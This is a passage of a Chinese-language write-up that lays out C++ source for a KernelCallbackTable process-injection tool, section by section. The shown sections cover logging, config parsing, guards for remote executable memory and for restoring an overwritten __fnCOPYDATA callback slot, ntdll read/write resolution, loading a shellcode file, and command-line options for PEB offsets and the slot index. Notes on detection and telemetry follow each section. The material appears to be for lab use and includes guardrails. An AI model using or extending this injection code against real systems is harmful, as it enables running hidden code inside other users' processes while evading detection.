    ULARGE_INTEGER u{}; u.LowPart = ft.dwLowDateTime; u.HighPart = ft.dwHighDateTime;  // 合并高低 32 位为 64 位计数
    long long ms = static_cast<long long>(u.QuadPart) / 10000LL - 11644473600000LL;  // 100ns→ms 并减去 epochs 差（11644473600000 ms）
    long long sec = ms / 1000; int msec = static_cast<int>(ms % 1000);  // 拆分为秒与秒内毫秒
    tm utc{}; _gmtime64_s(&utc, &sec);  // 转 UTC 日历字段；年份需 +1900、月份需 +1
    char buf[64];
    std::snprintf(buf, sizeof(buf), "%04d-%02d-%02dT%02d:%02d:%02d.%03dZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, msec);  // 毫秒按三位补零输出
    return buf;
}
// LogLevel：D02 日志级别枚举，数值越小越详细，用于与 Logger::minLevel 比较。
enum LogLevel { kDebug = 0, kInfo = 1, kWarn = 2, kError = 3 };
// Logger：日志阈值与输出器。minLevel 在配置合并成功后由 cfg.logLevel 覆盖；
// Emit 无返回值，低于阈值时直接丢弃，stderr 写失败不改变程序退出码。
struct Logger {
    int minLevel = kInfo;
    // Emit：向 stderr 输出一行 JSON Lines。输入 level（0..3）、event、rc（0..4）、
    // msg（截断到 256 字符）、可选 err（非空才写，同样截断）与 extra（调用方构造的数值型扩展字段）；
    // 无返回值；component 固定 kctinject，session_id/task_id 为空串。
    void Emit(int level, const char* event, int rc, const std::string& msg,
              const std::string& err = "", const std::string& extra = "") const {
        if (level < minLevel) return;  // 级别过滤：低于阈值的日志不输出
        static const char* kNames[] = {"DEBUG", "INFO", "WARN", "ERROR"};  // 级别名表，按枚举值索引
        std::string line = "{\"ts\":\"" + UtcNowIso() + "\",\"level\":\"" + kNames[level] +
            "\",\"component\":\"kctinject\",\"event\":\"" + JsonEscape(event) +
            "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
            ",\"msg\":\"" + JsonEscape(msg.substr(0, 256)) + "\"";  // 固定字段按 D02 顺序拼接，限制单条长度
        if (!err.empty()) line += ",\"err\":\"" + JsonEscape(err.substr(0, 256)) + "\"";  // 可选 err 非空才追加并转义
        if (!extra.empty()) line += "," + extra; // 调用方构造的数值型扩展字段
        line += "}\n";  // 结束对象并补换行，保证一行一条 JSON
        std::fputs(line.c_str(), stderr); std::fflush(stderr);  // 写 stderr 并立即刷新，重定向时实时落盘
    }
};
// NumField：把数值型扩展字段格式化为 "name":value（不含外层花括号），供 Logger::Emit 的 extra 使用。
std::string NumField(const char* name, unsigned long long value) {
    return std::string("\"") + name + "\":" + std::to_string(value);
}
// HexStatus：把 NTSTATUS 按 32 位无符号十六进制输出为 0xXXXXXXXX，保留原始失败码供排查。
std::string HexStatus(NTSTATUS st) {
    char b[24]; std::snprintf(b, sizeof(b), "0x%08X", static_cast<unsigned int>(st)); return b;
}
// NtStatusName：把已知 NTSTATUS 映射为符号名；未列入的返回 UNKNOWN_NTSTATUS，不改变退出码归类。
const char* NtStatusName(NTSTATUS st) {
    if (st == kStatusSuccess) return "STATUS_SUCCESS";
    if (st == kStatusInfoLengthMismatch) return "STATUS_INFO_LENGTH_MISMATCH";
    if (st == kStatusAccessDenied) return "STATUS_ACCESS_DENIED";
    if (st == kStatusInvalidHandle) return "STATUS_INVALID_HANDLE";
    if (st == kStatusInvalidParameter) return "STATUS_INVALID_PARAMETER";
    if (st == kStatusNoMemory) return "STATUS_NO_MEMORY";
    if (st == kStatusPartialCopy) return "STATUS_PARTIAL_COPY";
    if (st == kStatusProcessTerminating) return "STATUS_PROCESS_IS_TERMINATING";
    return "UNKNOWN_NTSTATUS";
}
// RcFromNtStatus：把失败 NTSTATUS 归类为 D02 退出码：ACCESS_DENIED 归 4（E_PERM），
// INVALID_HANDLE/PROCESS_IS_TERMINATING/NO_MEMORY 归 2（E_INTERNAL），其余归 3（E_VERIFY）。
int RcFromNtStatus(NTSTATUS st) {
    if (st == kStatusAccessDenied) return kExitPerm;
    if (st == kStatusInvalidHandle || st == kStatusProcessTerminating || st == kStatusNoMemory) return kExitNet;
    return kExitVerify; // INVALID_PARAMETER / PARTIAL_COPY / INFO_LENGTH_MISMATCH 等
}
// RcFromWin32：把 Win32 错误码归类为 D02 退出码：ACCESS_DENIED 归 4，
// 参数/路径类归 1，超时与其他运行期错误归 2。
int RcFromWin32(DWORD e) {
    if (e == ERROR_ACCESS_DENIED) return kExitPerm;
    if (e == ERROR_INVALID_PARAMETER || e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) return kExitArg;
    if (e == ERROR_TIMEOUT) return kExitNet;
    return kExitNet;
}
```
条件：见卡头前提；本段另需 `stderr` 可写（重定向到文件时由调用方放在仅当前用户可读写的隔离目录，测试后删除）。
检测/噪声：日志为本程序自产记录，不是系统遥测；不含桩内容与凭据，但 `msg` 与扩展字段含 PID、地址与句柄，属本机操作留痕；写文件由调用方 shell 触发。

### 3. 最小扁平 JSON 解析与基础值转换

本段提供 `ParseJsonObject` 与 `ParseUint32`、`ParseLogLevel`、`GetEnv`：解析器只接受 1 MiB 内、无 BOM 的扁平 JSON 对象（字符串/数字/布尔），拒绝嵌套、`\u` 转义与重复键，输出 `JsonObject` 供后续类型校验。语法或值转换失败分别返回 `E_JSON`/`E_VERIFY`，由 `MergeConfig` 记 `fatal` 退出 3，环境变量非法值同样退出 3。

```cpp
// KernelCallbackTable注入.cpp 第 3/10 段：最小扁平 JSON 解析与基础值转换
// ===== 3) 最小扁平 JSON 对象解析（字符串/数字/布尔，拒绝 BOM、嵌套、\u、重复键） =====
// JsonValue：扁平 JSON 字段值的表示。text 保存原始文本（字符串已解码），
// isString/isNumber/isBool 标记类型，供 MergeConfig 做字段类型校验（不符归 E_VERIFY）。
struct JsonValue { std::string text; bool isString = false, isNumber = false, isBool = false; };
// JsonObject：顶层字段表，按字典序保存；不接受嵌套对象/数组与 \u 转义。
using JsonObject = std::map<std::string, JsonValue>;
// ParseJsonObject：把配置文本解析为扁平 JsonObject。输入 s 与输出 out、err；返回 true 表示语法有效。
// 失败分支：超 1 MiB、UTF-8 BOM、顶层非对象、非法键/值、重复键、嵌套或尾随内容均写 E_JSON 原因并返回 false。
bool ParseJsonObject(const std::string& s, JsonObject& out, std::string& err) {
    if (s.size() > 1024 * 1024) { err = "E_JSON: config exceeds 1 MiB"; return false; }  // D02 配置文件上限 1 MiB
    if (s.size() >= 3 && static_cast<unsigned char>(s[0]) == 0xEF && static_cast<unsigned char>(s[1]) == 0xBB && static_cast<unsigned char>(s[2]) == 0xBF) {
        err = "E_JSON: UTF-8 BOM"; return false;  // 拒绝 EF BB BF BOM，只接受 UTF-8 无 BOM
    }
    size_t i = 0;  // 单遍扫描位置
    // SkipWs lambda：跳过 JSON 允许的四种空白（空格、制表、回车、换行），不改动其他字符。
    auto SkipWs = [&]() { while (i < s.size() && (s[i] == ' ' || s[i] == '\t' || s[i] == '\r' || s[i] == '\n')) ++i; };
    // ParseStr lambda：解析双引号字符串并解码简单转义（\\、\"、\/、\n、\r、\t）到 val。
    // 返回 false 表示起始引号缺失、未转义控制字符、非法转义、不支持 \u 或字符串未闭合。
    auto ParseStr = [&](std::string& val) -> bool {
        if (i >= s.size() || s[i++] != '"') return false;  // 起始必须是双引号
        val.clear();  // 清空输出，避免残留旧值
        while (i < s.size()) {
            unsigned char c = static_cast<unsigned char>(s[i++]);  // 逐字节读取并前移
            if (c == '"') return true;  // 未转义引号结束字符串
            if (c < 0x20) return false;  // 未转义控制字符违反 RFC 8259
            if (c == '\\') {
                if (i >= s.size()) return false;  // 反斜杠后缺字符：截断转义
                char e = s[i++];  // 取转义类型字符
                if (e == '\\' || e == '"' || e == '/') val += e;  // 简单单字符转义原样写入
                else if (e == 'n') val += '\n';  // n 转换行
                else if (e == 'r') val += '\r';  // r 转回车
                else if (e == 't') val += '\t';  // t 转制表符
                else return false; // 不支持 \u 转义
            } else val += static_cast<char>(c);  // 普通字节（含 UTF-8 多字节）原样写入
        }
        return false;  // 文本耗尽仍未闭合引号
    };
    SkipWs();  // 跳过对象前的空白
    if (i >= s.size() || s[i++] != '{') { err = "E_JSON: top level is not object"; return false; }  // 顶层必须为对象
    SkipWs();
    if (i < s.size() && s[i] == '}') return ++i == s.size();  // 空对象 {} 仅允许后跟空白或结束
    while (i < s.size()) {
        std::string key; JsonValue v;
        if (!ParseStr(key)) { err = "E_JSON: invalid key"; return false; }  // 键必须是合法字符串
        SkipWs();
        if (i >= s.size() || s[i++] != ':') { err = "E_JSON: missing colon"; return false; }  // 键值之间必须有冒号
        SkipWs();
        if (i < s.size() && s[i] == '"') {
            if (!ParseStr(v.text)) { err = "E_JSON: invalid string"; return false; }  // 字符串值：解码后标记 str
            v.isString = true;
        } else if (i < s.size() && (std::isdigit(static_cast<unsigned char>(s[i])) || s[i] == '-')) {
            size_t beg = i;  // 记录数字词法起点
            if (s[i] == '-') ++i;  // 可选负号
            while (i < s.size() && std::isdigit(static_cast<unsigned char>(s[i]))) ++i;  // 整数部分
            if (i < s.size() && s[i] == '.') { ++i; while (i < s.size() && std::isdigit(static_cast<unsigned char>(s[i]))) ++i; }  // 可选小数部分
            v.text = s.substr(beg, i - beg); v.isNumber = true;  // 保留文本供 ParseUint32 判非负整数
        } else if (s.compare(i, 4, "true") == 0) { v.text = "true"; v.isBool = true; i += 4; }
        else if (s.compare(i, 5, "false") == 0) { v.text = "false"; v.isBool = true; i += 5; }
        else { err = "E_JSON: nested or unsupported value"; return false; }  // 拒绝对象/数组/null 等嵌套或不支持值
        if (out.count(key)) { err = "E_JSON: duplicate key"; return false; }  // 重复键按 E_JSON 拒绝
        out[key] = v;
        SkipWs();
        if (i < s.size() && s[i] == ',') { ++i; SkipWs(); continue; }  // 逗号后继续读取下一对
        if (i < s.size() && s[i] == '}') { ++i; break; }  // 右花括号结束对象
        err = "E_JSON: missing comma or brace"; return false;  // 非逗号也非右花括号即语法错
    }
    SkipWs();
    if (i != s.size()) { err = "E_JSON: trailing content"; return false; }  // 对象后只允许空白
    return true;  // 全部字段解析完成
}
// ParseUint32：把十进制无符号文本解析为 uint32_t。输入 t、输出 v；
// 返回 false 表示空串、超 10 位、带正负号、含非数字或超过 0xFFFFFFFF，调用方据此归 E_ARG/E_VERIFY。
bool ParseUint32(const std::string& t, uint32_t& v) {
    if (t.empty() || t.size() > 10 || t[0] == '-' || t[0] == '+') return false;  // 拒绝空串、超长与显式符号
    unsigned long long acc = 0;  // 用 64 位累加以检测 32 位溢出
    for (char c : t) {
        if (!std::isdigit(static_cast<unsigned char>(c))) return false;  // 只接受纯十进制数字
        acc = acc * 10 + static_cast<unsigned int>(c - '0');
        if (acc > 0xFFFFFFFFULL) return false;  // 超过 uint32_t 上限即失败
    }
    v = static_cast<uint32_t>(acc); return true;  // 写入结果
}
// ParseLogLevel：把级别名 DEBUG/INFO/WARN/ERROR 转为 0..3 并写入 level；
// 无法识别返回 false，命令行归 E_ARG、JSON/环境归 E_VERIFY。
bool ParseLogLevel(const std::string& v, int& level) {
    if (v == "DEBUG") { level = kDebug; return true; }
    if (v == "INFO") { level = kInfo; return true; }
    if (v == "WARN") { level = kWarn; return true; }
    if (v == "ERROR") { level = kError; return true; }
    return false;
}
// GetEnv：读取非空环境变量到 v。输入变量名，返回 true 表示变量存在且非空；
// 空串或未设置返回 false（D02：空环境变量不覆盖下层配置）。
bool GetEnv(const char* name, std::string& v) {
    const char* p = std::getenv(name);
    if (!p || !*p) return false;  // 未设置或空串都视为未提供
    v = p; return true;
}
```
条件：见卡头前提；本段另需输入文本已由 `MergeConfig` 限制在 1 MiB 内且为 UTF-8 无 BOM；解析器仅支持扁平对象与简单转义。
检测/噪声：无独立行为，随主流程（配置合并 MergeConfig）触发；纯内存解析不产生文件或进程事件。

### 4. RAII 守卫与目标映像/模块/窗口护栏

本段定义三类 RAII 守卫（`HandleGuard`、`RemoteMemGuard`、`SlotRestoreGuard`），析构顺序保证先恢复槽位、再释放远程页、最后关闭句柄；随后给出系统关键映像名黑名单、规范用户态地址校验、`user32.dll` 模块区间校验与 `EnumWindows` 顶层窗口定位。只读查询失败按保守拒绝返回 `false`，由调用方退出 1/3，不对目标执行写入。

```cpp
// KernelCallbackTable注入.cpp 第 4/10 段：RAII 守卫与目标映像/模块/窗口护栏
// ===== 4) RAII 守卫：析构顺序为先恢复槽位、再释放远程页、最后关句柄 =====
// HandleGuard：进程或模块快照句柄的独占守卫，析构时关闭有效句柄；禁止拷贝避免重复关闭。
struct HandleGuard {
    HANDLE h;
    explicit HandleGuard(HANDLE x) : h(x) {}
    ~HandleGuard() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); }  // 排除空句柄与 INVALID_HANDLE_VALUE
    HandleGuard(const HandleGuard&) = delete;
    HandleGuard& operator=(const HandleGuard&) = delete;
};
// RemoteMemGuard：远程可执行页守卫。armed 为真且 base/hProc 有效时析构调用
// VirtualFreeEx(MEM_RELEASE)；超时或恢复失败路径显式置 armed=false，有意保留远程页。
struct RemoteMemGuard {
    HANDLE hProc; PVOID base; bool armed;
    ~RemoteMemGuard() { if (armed && base && hProc) VirtualFreeEx(hProc, base, 0, MEM_RELEASE); }  // MEM_RELEASE 时 dwSize 必须为 0
};
// SlotRestoreGuard：回调槽位恢复守卫，持有写回原指针所需句柄、函数指针、槽位地址与原值。
// armed 由覆写成功后置位；Restore 写回原指针并读回校验，失败时保持页不被释放以防悬空回调。
struct SlotRestoreGuard {
    HANDLE hProc; PNtWriteVirtualMemory pWrite; PNtReadVirtualMemory pRead;
    PVOID slotAddr; ULONG_PTR original; bool armed = false;
    // Restore：写回原槽位指针并读回校验。输入 log 与 pid，返回 true 表示恢复且校验一致；
    // 写回失败/短写记 slot.restore_fail，读回不符记 slot.restore_verify_fail，均返回 false；
    // armed 为 false（覆写未成功）时视为无需恢复并直接返回 true。
    bool Restore(const Logger& log, uint32_t pid) {
        if (!armed) return true;  // 尚未启用守卫（覆写未成功）时无需恢复
        SIZE_T written = 0;
        NTSTATUS st = pWrite(hProc, slotAddr, &original, sizeof(ULONG_PTR), &written);  // 写回原 8 字节函数指针
        if (!NT_SUCCESS(st) || written != sizeof(ULONG_PTR)) {
            log.Emit(kError, "slot.restore_fail", RcFromNtStatus(st), "restore original callback slot failed", std::string("E_NTSTATUS: ") + NtStatusName(st) + " " + HexStatus(st), NumField("pid", pid) + "," + NumField("nt_status", static_cast<unsigned int>(st)));
            armed = false; return false; // 不释放远程页，避免目标后续回调悬空
        }
        ULONG_PTR readBack = 0; SIZE_T got = 0;
        st = pRead(hProc, slotAddr, &readBack, sizeof(ULONG_PTR), &got);  // 读回槽位做一致性校验
        bool ok = NT_SUCCESS(st) && got == sizeof(ULONG_PTR) && readBack == original;  // 成功、读满 8 字节且等于原值
        log.Emit(ok ? kInfo : kError, ok ? "slot.restored" : "slot.restore_verify_fail", ok ? kExitOk : kExitVerify, ok ? "original callback pointer restored and verified" : "restore read-back mismatch", "", NumField("pid", pid) + "," + NumField("slot_original", static_cast<unsigned long long>(original)));
        armed = false; return ok;  // 无论校验成败都解除守卫，避免析构重复写
    }
};
// ===== 5) 护栏、模块与窗口查询 =====
// IsBlockedImage：按小写映像文件名拒绝系统关键进程（System/Registry/MemCompression 与
// smss/csrss/wininit/services/lsass/winlogon/svchost/lsaiso/dwm/explorer）。
// 输入文件名，命中返回 true，由 Run 记 target.reject 并退出 1；仅为辅助护栏，不构成安全边界。
bool IsBlockedImage(const std::wstring& name) {
    static const wchar_t* kBlocked[] = {
        L"system", L"registry", L"memcompression", L"smss.exe", L"csrss.exe",
        L"wininit.exe", L"services.exe", L"lsass.exe", L"winlogon.exe",
        L"svchost.exe", L"lsaiso.exe", L"dwm.exe", L"explorer.exe"
    };
    for (const wchar_t* b : kBlocked) if (name == b) return true;  // 精确匹配黑名单项
    return false;
}
// IsCanonicalUserAddress：校验读出的指针是否为规范用户态地址（非空、8 字节对齐、≤0x00007FFFFFFFFFFF）。
// 用于过滤 PEB 字段或回调槽位因偏移错误读到的垃圾值，返回 true 表示通过。
bool IsCanonicalUserAddress(ULONG_PTR a) {
    return a != 0 && (a % sizeof(ULONG_PTR)) == 0 && a <= 0x00007FFFFFFFFFFFULL;
}
// IsInsideUser32：校验 __fnCOPYDATA 原指针是否落在目标进程 user32.dll 模块区间内，
// 防止槽位索引错误导致误改其他回调。输入地址与 pid，用 CreateToolhelp32Snapshot 枚举模块；
// 快照失败或找不到 user32.dll 返回 false（保守拒绝）。
bool IsInsideUser32(ULONG_PTR addr, DWORD pid) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);  // 同时枚举 32/64 位模块
    if (snap == INVALID_HANDLE_VALUE) return false;  // 快照失败：无法验证，按失败处理
    HandleGuard g(snap); MODULEENTRY32W me{}; me.dwSize = sizeof(me);  // 守卫确保快照句柄必关闭，并初始化结构大小
    for (BOOL ok = Module32FirstW(snap, &me); ok; ok = Module32NextW(snap, &me)) {
        if (_wcsicmp(me.szModule, L"user32.dll") == 0) {  // 不区分大小写匹配模块名
            ULONG_PTR base = reinterpret_cast<ULONG_PTR>(me.modBaseAddr);
            return addr >= base && addr < base + me.modBaseSize;  // 半开区间 [base, base+size)
        }
    }
    return false;  // 未找到 user32.dll
}
// WindowSearch：EnumWindows 回调的上下文。pid 为目标进程 ID，found 保存首个可见顶层窗口句柄。
struct WindowSearch { DWORD pid = 0; HWND found = nullptr; };
// EnumWindowCb：EnumWindows 的逐窗口回调。输入 hwnd 与 lp（WindowSearch*），始终返回 TRUE 继续枚举；
// 仅当窗口属于目标 PID、可见、无 Owner 且尚未找到时记录 found，取首个可见顶层窗口。
BOOL CALLBACK EnumWindowCb(HWND hwnd, LPARAM lp) {
    auto* s = reinterpret_cast<WindowSearch*>(lp); DWORD pid = 0;
    if (GetWindowThreadProcessId(hwnd, &pid) != 0 && pid == s->pid && IsWindowVisible(hwnd) && GetWindow(hwnd, GW_OWNER) == nullptr && !s->found) {
        s->found = hwnd; // 取目标 PID 的首个可见顶层窗口
    }
    return TRUE;  // 继续枚举其余窗口
}
```
条件：见卡头前提；本段另需目标进程可创建模块快照且存在可见顶层窗口，否则对应护栏返回 `false`/未找到并由调用方退出 1/3。
检测/噪声：本段无独立写入；`CreateToolhelp32Snapshot`/`EnumWindows` 为只读本地查询，通常不产生目标侧遥测；守卫动作随主流程（Run 的失败与恢复分支）触发。

### 5. ntdll 导出解析、版本与桩文件读取

本段提供 `LoadNativeApi`、`LocalBuildNumber`、`LoadPayload` 与 `ReadRemoteExact`：从已加载的 `ntdll.dll` 解析四个原生导出，读取本机 OS 构建号，把自备无害桩限制在 1 B–16 MiB 内一次读满，并提供带短读拒绝的远程精确读取。导出缺失或构建号不匹配退出 3，桩文件不可读/超长/短读按 1/2/3/4 返回，均不打开目标进程。

```cpp
// KernelCallbackTable注入.cpp 第 5/10 段：ntdll 导出解析、版本与桩文件读取
// LoadNativeApi：从已加载 ntdll.dll 解析四个导出地址并写入 api。
// 返回 true 表示四个指针均非空；任一为空返回 false，Run 记 api.fail 并退出 3（E_VERIFY），不打开目标进程。
bool LoadNativeApi(NativeApi& api) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");  // 取已加载模块，不增加引用计数、无需释放
    if (!ntdll) return false;  // ntdll 缺失：无法继续
    api.QueryInformationProcess = reinterpret_cast<PNtQueryInformationProcess>(GetProcAddress(ntdll, "NtQueryInformationProcess"));  // 查询 PBI/保护信息
    api.ReadVirtualMemory = reinterpret_cast<PNtReadVirtualMemory>(GetProcAddress(ntdll, "NtReadVirtualMemory"));  // 读 PEB/参数/回调表
    api.WriteVirtualMemory = reinterpret_cast<PNtWriteVirtualMemory>(GetProcAddress(ntdll, "NtWriteVirtualMemory"));  // 覆写与恢复回调槽位
    api.RtlGetVersion = reinterpret_cast<PRtlGetVersion>(GetProcAddress(ntdll, "RtlGetVersion"));  // 读取本机真实构建号
    return api.QueryInformationProcess && api.ReadVirtualMemory && api.WriteVirtualMemory && api.RtlGetVersion;  // 四个导出全部就绪才算成功
}
// LocalBuildNumber：通过 RtlGetVersion 读取本机 OS 构建号。输入 api，
// 返回 dwBuildNumber；调用失败返回 0，由 Run 记 os.build_mismatch 并退出 3（E_VERSION）。
uint32_t LocalBuildNumber(const NativeApi& api) {
    RTL_OSVERSIONINFOW vi{}; vi.dwOSVersionInfoSize = sizeof(vi);  // 初始化结构并声明大小
    return api.RtlGetVersion(&vi) == 0 ? vi.dwBuildNumber : 0;  // 成功返回构建号，失败返回 0 作为哨兵
}
// LoadPayload：读取自备无害测试桩文件到 data。输入 path，输出 data、rc 与 err；
// 返回 true 表示读入完整且长度在 1 B..16 MiB；false 时 rc 取 1/2/3/4，err 为 E_ARG/E_VERIFY 原因。
bool LoadPayload(const std::string& path, std::vector<unsigned char>& data, int& rc, std::string& err) {
    if (path.empty() || path.size() > 260) { rc = kExitArg; err = "E_ARG: shellcode_file path invalid"; return false; }  // D02 路径长度 1..260
    std::ifstream f(path, std::ios::binary | std::ios::ate);  // 二进制打开并定位末尾以取文件大小
    if (!f) {
        rc = (GetLastError() == ERROR_ACCESS_DENIED) ? kExitPerm : kExitArg;  // 拒绝访问归 4，其余打开失败归 1
        err = "E_NOT_FOUND: cannot open shellcode_file"; return false;
    }
    std::streamoff size = f.tellg();  // 以文件长度作为预期读取字节数
    if (size < 1 || static_cast<unsigned long long>(size) > kMaxPayloadBytes) {
        rc = kExitVerify; err = "E_VERIFY: payload size must be 1 B..16 MiB"; return false;  // 空文件或超 16 MiB 直接拒绝
    }
    data.resize(static_cast<size_t>(size));  // 按预期长度分配缓冲
    f.seekg(0, std::ios::beg); f.read(reinterpret_cast<char*>(data.data()), size);  // 回开头一次读满
    if (static_cast<size_t>(f.gcount()) != data.size()) {
        rc = kExitVerify; err = "E_VERIFY: short read of shellcode_file"; return false;  // 短读按校验失败处理，不使用不完整桩
    }
    return true;  // 桩文件完整读入
}
// ReadRemoteExact：经 NtReadVirtualMemory 从目标地址 addr 精确读取 len 字节到 buf。
// 返回 true 需同时满足 NT_SUCCESS 与 got == len；任一不符即返回 false，由调用方归 E_VERIFY 并终止流程。
bool ReadRemoteExact(const NativeApi& api, HANDLE hProc, PVOID addr, PVOID buf, SIZE_T len) {
    SIZE_T got = 0;  // 接收实际读取字节数
    return NT_SUCCESS(api.ReadVirtualMemory(hProc, addr, buf, len, &got)) && got == len;  // 拒绝短读，避免用残缺数据解析指针
}
```
条件：见卡头前提；本段另需 `ntdll.dll` 正常加载且 `<SHELLCODE_FILE>` 指向可读的 1 B–16 MiB 无害测试桩文件。
检测/噪声：打开并读取本地桩文件属于文件访问，可被文件审计记录；`GetModuleHandleW`/`GetProcAddress` 与 `RtlGetVersion` 属常规进程加载查询，不单独对应注入行为。

### 6. 命令行解析与四层字段覆盖辅助

本段定义 `Cli` 结构与 `ParseCli`、`ApplyJsonUint`、`ApplyEnvUint`：逐个解析布局、占位符与运行选项，按十进制 uint32_t 与枚举做语法校验，并提供 JSON/环境变量整数字段的统一取值与显式来源标记。未知参数、缺值、非法级别或 `--timeout-ms` 越界返回 1（`E_ARG`），JSON/环境数值类型不符由 `MergeConfig` 归 3（`E_VERIFY`）。

```cpp
// KernelCallbackTable注入.cpp 第 6/10 段：命令行解析与四层字段覆盖辅助
// ===== 6) 配置合并：命令行 > CSKF_* 环境变量 > JSON > 编译期默认宏 =====
// Cli：命令行解析结果。各 bool 标记记录选项是否显式出现，用于最高优先级覆盖；
// 数值字段先经 ParseUint32 校验，timeoutVal 默认 5000 且限制 100..600000。
struct Cli {
    bool pid = false, shellcode = false, config = false, logLevel = false, labRoot = false, timeout = false;
    bool build = false, pebParams = false, pebCallback = false, paramsCallback = false, slot = false;
    uint32_t pidVal = 0, buildVal = 0, pebParamsVal = 0, pebCallbackVal = 0, paramsCallbackVal = 0, slotVal = 0, timeoutVal = 5000;
    std::string shellcodeVal, configVal, logLevelVal, labRootVal;
    bool selfTest = false, help = false;
};
// ParseCli：解析 argc/argv 并写入 Cli。输入命令行与输出 c；返回 kExitOk 表示语法合法，
// 未知参数、缺值、非十进制整数、非法日志级别或 --timeout-ms 越界均返回 kExitArg（1）。
// --help 命中后立即 break，不再解析后续参数。
int ParseCli(int argc, char** argv, Cli& c) {
    for (int i = 1; i < argc; ++i) {  // 从第一个参数开始单遍扫描
        std::string a = argv[i];  // 复制当前参数便于比较与后续报错
        // Val lambda：读取当前选项的下一个参数到 out；缺值时返回 false，成功时前移 i 跳过已消费值。
        auto Val = [&](std::string& out) -> bool {
            if (i + 1 >= argc) return false;  // 已是最后一个参数：缺值
            out = argv[++i]; return true;  // 取下一个参数并前移下标
        };
        // Uint lambda：先取下一个参数再按十进制无符号整数解析，二者任一失败即返回 false。
        auto Uint = [&](uint32_t& out) -> bool {
            std::string v; return Val(v) && ParseUint32(v, out);
        };
        if (a == "--help") { c.help = true; break; }  // 仅帮助请求：立即停止解析
        else if (a == "--selftest") c.selfTest = true;  // 仅离线自检开关
        else if (a == "--pid") { if (!Uint(c.pidVal)) return kExitArg; c.pid = true; }  // 目标 PID 与显式标记
        else if (a == "--shellcode") { if (!Val(c.shellcodeVal)) return kExitArg; c.shellcode = true; }  // 桩文件路径
        else if (a == "--config") { if (!Val(c.configVal)) return kExitArg; c.config = true; }  // 显式配置入口路径
        else if (a == "--log-level") { int lvl = 0; if (!Val(c.logLevelVal) || !ParseLogLevel(c.logLevelVal, lvl)) return kExitArg; c.logLevel = true; }  // 枚举值在命令行即校验
        else if (a == "--lab-root") { if (!Val(c.labRootVal)) return kExitArg; c.labRoot = true; }  // 可选目标映像前缀护栏
        else if (a == "--timeout-ms") { if (!Uint(c.timeoutVal) || c.timeoutVal < 100 || c.timeoutVal > 600000) return kExitArg; c.timeout = true; }  // 限制 100..600000 ms
        else if (a == "--build-number") { if (!Uint(c.buildVal)) return kExitArg; c.build = true; }  // 目标构建号
        else if (a == "--peb-params-offset") { if (!Uint(c.pebParamsVal)) return kExitArg; c.pebParams = true; }  // PEB 中 ProcessParameters 偏移
        else if (a == "--peb-callback-offset") { if (!Uint(c.pebCallbackVal)) return kExitArg; c.pebCallback = true; }  // PEB 中回调表指针偏移
        else if (a == "--params-callback-offset") { if (!Uint(c.paramsCallbackVal)) return kExitArg; c.paramsCallback = true; }  // 参数结构中回调表偏移
        else if (a == "--slot-index") { if (!Uint(c.slotVal)) return kExitArg; c.slot = true; }  // __fnCOPYDATA 槽位索引
        else return kExitArg; // 未知参数或缺值 -> 1 (E_ARG)
    }
    return kExitOk;  // 全部参数合法
}
// ApplyJsonUint：从 JSON 字段表读取整数键 key 到 v，成功时置 set=true。
// 字段缺失返回 true 且不改 set；字段存在但非数字或超出 uint32_t 返回 false，由 MergeConfig 归 E_VERIFY(3)。
bool ApplyJsonUint(const JsonObject& o, const char* key, uint32_t& v, bool& set) {
    auto it = o.find(key); if (it == o.end()) return true;  // 缺失字段由后续层决定
    if (!it->second.isNumber || !ParseUint32(it->second.text, v)) return false;  // 类型/范围不符即拒绝
    set = true; return true;  // 标记该布局字段已有显式来源
}
// ApplyEnvUint：读取非空的 CSKF_* 数字环境变量到 v，成功时置 set=true。
// 变量未设置或为空返回 true 且不改 set；存在但非 uint32_t 返回 false，由 MergeConfig 归 E_VERIFY(3)。
bool ApplyEnvUint(const char* env, uint32_t& v, bool& set) {
    std::string s; if (!GetEnv(env, s)) return true;  // 空或未设置视为不覆盖
    if (!ParseUint32(s, v)) return false;  // 如 CSKF_TARGET_PID=abc 按 E_VERIFY 拒绝
    set = true; return true;  // 标记显式来源
}
```
条件：见卡头前提；本段另需命令行参数按 ANSI 代码页传入，数值选项仅接受不带符号的十进制 uint32_t。
检测/噪声：无独立行为，随主流程（配置合并 MergeConfig）触发；纯参数解析不产生目标侧改动，工具进程启动的命令行可由 Sysmon 1/4688 记录。

### 7. 四层配置合并与布局范围校验

`MergeConfig` 按「编译期默认宏 → JSON → `CSKF_*` 环境变量 → 命令行」的覆盖顺序合并四层配置，对字段类型、日志级别、超时范围、必填占位符与布局范围逐项校验。输入 `argc`/`argv` 与 `log`，输出 `Config`；`--help` 返回 0，参数或必填项缺失返回 1，JSON/类型错误及五项布局未核实或越界返回 3，成功时更新 `log.minLevel` 并记 `config.loaded`。

```cpp
// KernelCallbackTable注入.cpp 第 7/10 段：四层配置合并与布局范围校验
// MergeConfig：按 D02 优先级合并四层配置并校验，是 main 的第一个调用。
// 输入 argc/argv 与 log，输出 cfg；返回 0 表示成功（含仅 --help），
// 1 表示命令行/必填占位符/显式配置错误（E_ARG），
// 3 表示 JSON、字段类型、环境数值或布局未核实/越界（E_JSON/E_VERIFY）。
// 成功时把 cfg.logLevel 写入 log.minLevel；失败时已写 fatal/layout.* 日志供 main 按码退出。
int MergeConfig(int argc, char** argv, Config& cfg, const Logger& log) {
    Cli c; int r = ParseCli(argc, argv, c);  // 先解析命令行，非法参数直接退出 1
    if (r != kExitOk || c.help) { cfg.help = c.help; return r; }  // --help 不继续读取配置或校验布局
    cfg.selfTest = c.selfTest;  // 传递离线自检开关
    // 编译期默认宏（仅 D02 固定占位符有靶场默认；布局值无默认）
#ifdef CSKF_LOG_LEVEL_DEFAULT
    ParseLogLevel(CSKF_LOG_LEVEL_DEFAULT, cfg.logLevel);  // 仅在编译时提供宏时生效，可被后续层覆盖
#endif
#ifdef CSKF_CONFIG_DEFAULT
    cfg.configFile = CSKF_CONFIG_DEFAULT;  // 默认配置入口路径
#endif
    std::string envConfig;
    bool hasEnvConfig = GetEnv("CSKF_CONFIG", envConfig);  // 非空环境变量作为显式配置路径
